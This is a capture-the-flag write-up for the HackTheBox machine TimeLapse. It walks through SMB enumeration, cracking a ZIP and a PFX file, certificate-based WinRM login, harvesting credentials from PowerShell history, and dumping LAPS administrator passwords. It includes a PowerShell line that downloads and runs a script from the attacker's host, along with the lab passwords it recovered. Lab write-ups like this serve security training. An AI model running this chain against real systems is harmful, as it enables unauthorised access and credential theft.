---
title: "TimeLapse HackTheBox Writeup: PFX Recovery and WinRM Authentication"
description: >-
  TimeLapse HackTheBox Easy Windows machine writeup covering SMB Enumeration,
  Cracking ZIP Password Protected File (fcrackzip), Cracking and reading .PFX
  File (crackpkcs12), Gaining SSL access with Evil
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - timelapse
  - smb-enumeration
  - cracking-zip-password-protected-file-fcrackzip
  - cracking-and-reading-pfx-file-crackpkcs12
  - gaining-ssl-access-with-evil-winrm
  - penetration-testing
  - privilege-escalation
---

# TimeLapse

{% embed url="https://app.hackthebox.com/machines/452" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* Cracking ZIP Password Protected File (fcrackzip)
* Cracking and reading .PFX File (crackpkcs12)
* Gaining SSL access with Evil-WinRM
* Information Leakage - Reading the user's Powershell history (User Pivoting)
* Abusing LAPS to get passwords (Get-LAPSPasswords.ps1) (Privilege Escalation)
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.<br>

<figure><img src="../../../.gitbook/assets/image (2106).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2107).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.152 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1615).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**/ Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1616).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49726,59126 10.10.11.152 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1617).png" alt=""><figcaption></figcaption></figure>

#### Configuration of /etc/hosts file for DNS resolution.

<figure><img src="../../../.gitbook/assets/image (1619).png" alt=""><figcaption></figcaption></figure>

## **List and exploitation:**

### Identify the machine name and domain

Using CrackMapExec to identify the name of the machine and its domain.

```bash
crackmapexec smb 10.10.11.152
```

<figure><img src="../../../.gitbook/assets/image (1618).png" alt=""><figcaption></figcaption></figure>

### List shared files with SMB:

Using smbclient and smbmap to list shared files.

```bash
smbclient -L 10.10.11.152 -N
```

<figure><img src="../../../.gitbook/assets/image (1620).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.11.152 -u 'null'
```

<figure><img src="../../../.gitbook/assets/image (1621).png" alt=""><figcaption></figcaption></figure>

### **Access to shared folder and discovery of password protected ZIP file**

Exploration and identification of files in the shared folder, revealing a protected ZIP file.

```bash
smbclient //10.10.11.152/Shares -N
```

<figure><img src="../../../.gitbook/assets/image (1624).png" alt=""><figcaption></figcaption></figure>

### **ZIP file crack with fcrackzip**

Using fcrackzip to try to find the ZIP file password.

```bash
fcrackzip -v -u -D -p /usr/share/wordlists/rockyou.txt winrm_backup.zip
```

<figure><img src="../../../.gitbook/assets/image (1625).png" alt=""><figcaption></figcaption></figure>

### **Extraction from.PFX file**

<figure><img src="../../../.gitbook/assets/image (1627).png" alt=""><figcaption></figcaption></figure>

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out priv-key.pem -nodes
```

<figure><img src="../../../.gitbook/assets/image (1628).png" alt=""><figcaption></figcaption></figure>

### **Crack.PFX file password:**

#### To crack a pfx file by cracking the password, the crackpkcs12 tool will be used.

{% embed url="https://github.com/crackpkcs12/crackpkcs12" %}

```bash
crackpkcs12 -d /usr/share/wordlists/rockyou.txt legacyy_dev_auth.pfx
```

<figure><img src="../../../.gitbook/assets/image (1630).png" alt=""><figcaption></figcaption></figure>

### **Get private key and certificate from file. PFX**

Recovery of private key

<figure><img src="../../../.gitbook/assets/image (1632).png" alt=""><figcaption></figcaption></figure>

Recovery of certificate

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out certificate.pem
```

<figure><img src="../../../.gitbook/assets/image (1633).png" alt=""><figcaption></figcaption></figure>

### **SSL connection with Evil-WinRM using private key and certificate**

<figure><img src="../../../.gitbook/assets/image (1634).png" alt=""><figcaption></figcaption></figure>

```bash
evil-winrm -i 10.10.11.152 -c certificate.pem -k priv-key.pem -S
```

<figure><img src="../../../.gitbook/assets/image (1635).png" alt=""><figcaption></figcaption></figure>

### **Get first flag**

Obtaining the first flag, "user.txt"

<figure><img src="../../../.gitbook/assets/image (1636).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

**List of DC users and privileges with net users and whoami /priv**

Identification of users and privileges on the domain controller.

<figure><img src="../../../.gitbook/assets/image (1637).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1638).png" alt=""><figcaption></figcaption></figure>

#### **Analysis of user groups and discovery of user membership "svc/ deploy" in the group "LAPS/ Readers"**

<figure><img src="../../../.gitbook/assets/image (1639).png" alt=""><figcaption></figcaption></figure>

#### **Get user password "svc/ deploy" by reading the PowerShell history**

```bash
type AppData/Roaming/Microsoft/Windows/PowerShell/PSReadline/ConsoleHost_history.txt
```

<figure><img src="../../../.gitbook/assets/image (1640).png" alt=""><figcaption></figcaption></figure>

### **Password validation with CrackMapExec**

Confirmation of password validity obtained using CrackMapExec.

```bash
crackmapexec smb 10.10.11.152 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV'
```

<figure><img src="../../../.gitbook/assets/image (1641).png" alt=""><figcaption></figcaption></figure>

### **Login to Evil-WinRM using the user credentials "svc/ deploy"**

Connecting to the remote system using the user credentials "svc/ deploy" with Evil-WinRM.

<pre class="language-bash"><code class="lang-bash"><strong>evil-winrm -i 10.10.11.152 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -S
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1609).png" alt=""><figcaption></figcaption></figure>

### **Use of Get-LAPSPasswords to extract passwords**

{% embed url="https://github.com/kfosaaen/Get-LAPSPasswords" %}

#### **Download the Get-LAPSPasswords script**

```bash
python3 -m http.server 80
```

```bash
IEX(New-object Net.WebClient).downloadString('http://10.10.16.4/Get-LAPSPasswords.ps1')
```

<figure><img src="../../../.gitbook/assets/image (1610).png" alt=""><figcaption></figcaption></figure>

### **Script execution and recovery of administrative passwords**

<figure><img src="../../../.gitbook/assets/image (1611).png" alt=""><figcaption></figcaption></figure>

### **Administration password validation with CrackMapExec**

Confirmation of password validity obtained using CrackMapExec from the User Administrator.

```basic
crackmapexec smb 10.10.11.152 -u 'Administrator' -p '32x3WwoM$8}nr+jw0Z(wz)[@'
```

<figure><img src="../../../.gitbook/assets/image (1612).png" alt=""><figcaption></figcaption></figure>

### **Final connection with Evil-WinRM using administrator IDs**

Final connection to the system with administrative credentials via Evil-WinRM.

```bash
evil-winrm -i 10.10.11.152 -u 'Administrator' -p '32x3WwoM$8}nr+jw0Z(wz)[@' -S
```

<figure><img src="../../../.gitbook/assets/image (1613).png" alt=""><figcaption></figcaption></figure>

### **Final Flag Obtained :)**

<figure><img src="../../../.gitbook/assets/image (1614).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1411).png" alt="" width="563"><figcaption></figcaption></figure>
